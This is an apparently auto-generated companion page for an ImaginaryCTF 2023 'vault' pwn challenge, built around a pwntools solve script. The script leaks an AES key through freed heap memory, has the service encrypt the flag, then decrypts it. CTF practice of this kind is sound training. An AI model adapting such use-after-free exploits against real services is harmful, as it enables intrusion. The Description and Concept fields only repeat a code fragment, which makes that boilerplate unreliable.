# challenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5BFF7000A5439149`
> Repository: ImaginaryCTF/ImaginaryCTF-2023-Challenges
> Original path: Pwn/vault/challenge/solve.py
> Source: https://github.com/ImaginaryCTF/ImaginaryCTF-2023-Challenges/blob/4a1b779026c3b69a71bef1c8c29eb2e9f8dbee7e/Pwn/vault/challenge/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** ImaginaryCTF 2023 Challenges
**Difficulty:** 

## Description

conn = process() context.log_level = 'debug'

## Concept

conn = process() context.log_level = 'debug'

## Objective

Use the documented challenge script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- challenge
- binary_exploitation

## Tools

pwntools

## Phases

### analysis: Review the documented script

conn = process() context.log_level = 'debug'

**Expected:** The script's inputs and assumptions match the target.

### exploitation: challenge

Run the documented challenge script with challenge-specific values.

```python
from pwn import *
from aes import AES # custom AES with fixed sbox

context.binary = elf = ELF("./vuln")
#conn = process()
conn = remote("{target_ip}", 1337)
#context.log_level = 'debug'

conn.sendline(b"2") # delete cipher
conn.sendline(b"0") # aes

conn.sendline(b"3") # create secret
conn.sendline(b"0") # index 0
conn.sendline(b"aaaaaaaaaaaaaaaaaaaaaaaaaaa") # set secret
conn.sendline(b"2") # use NOP

conn.sendline(b"4") # delete secret
conn.sendline(b"0") # index 0

conn.sendline(b"5") # view secret
conn.recvuntil(b"ciphertext to view (0-15): ")
conn.sendline(b"0") # index

key = bytes.fromhex(conn.recv(3*8).decode()) + b'\0'*8 # get key

conn.sendline(b"6") # encrypt flag
conn.sendline(b"1") # index

conn.sendline(b"5") # view secret
conn.recvuntil(b"ciphertext to view (0-15): ")
conn.sendline(b"1") # index

c = AES(key)
flag = bytes.fromhex(conn.recvline().decode()) # get key
print(c.decrypt_cbc(flag, b'\0'*16)[12:])
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `ImaginaryCTF/ImaginaryCTF-2023-Challenges`
- Path: `Pwn/vault/challenge/solve.py`
- Commit: `4a1b779026c3b69a71bef1c8c29eb2e9f8dbee7e`
- URL: https://github.com/ImaginaryCTF/ImaginaryCTF-2023-Challenges/blob/4a1b779026c3b69a71bef1c8c29eb2e9f8dbee7e/Pwn/vault/challenge/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
